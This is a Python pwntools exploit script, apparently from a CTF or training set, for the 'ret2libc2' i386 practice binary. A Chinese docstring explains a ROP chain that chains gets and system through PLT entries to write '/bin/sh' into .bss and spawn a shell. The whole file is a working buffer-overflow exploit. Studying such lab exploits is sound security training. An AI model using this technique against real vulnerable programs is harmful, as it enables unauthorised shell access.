"""ret2libc2：程序里有 system@plt，但 "/bin/sh" 被删掉了 —— 用 gets 自己写一个。

目标
    ret/ret2libc2（i386，checksec：NX on / no canary / no PIE）

要素
    gets@plt   = 0x08048460
    system@plt = 0x08048490
    pop ebx;ret= 0x0804843d
    buf2       = 0x0804a080（.bss，可写可读，不需要可执行）

利用思路
    一次 ret 只能接一个函数调用，所以要把两条调用串起来，并且手工维护栈：
        1. gets(buf2)        —— 读入第二行 "/bin/sh"，写到 buf2
        2. pop ebx; ret      —— 把 buf2 弹进 ebx 并"吃掉"gets 的参数槽
        3. system(buf2)      —— 此时栈顶正好是 system 的返回地址槽和参数槽
    布局（返回地址之后）：
        [gets@plt][pop ebx;ret][buf2] [system@plt][占位返回地址][buf2]
    pop 在这里的作用等价于 cdecl 里函数返回后编译器插的 `add esp, 4`，
    把 gets 留下的参数从栈上清掉，让 system 的栈帧对齐。
"""

from __future__ import annotations

from pwn import flat

from ..common import finish, start

OFFSET = 0x70

GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX_RET = 0x0804843D
BUF2 = 0x0804A080

RET_PLACEHOLDER = 0xDEADBEEF

BANNER = b"What do you think ?"


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        GETS_PLT, POP_EBX_RET, BUF2,          # gets(buf2)
        SYSTEM_PLT, RET_PLACEHOLDER, BUF2,    # system(buf2)
    )


def main(commands: list[str] | None = None) -> None:
    io = start("ret2libc2")
    io.recvuntil(BANNER)
    io.sendline(payload())
    io.sendline(b"/bin/sh")  # 喂给链上第二次 gets
    finish(io, commands)
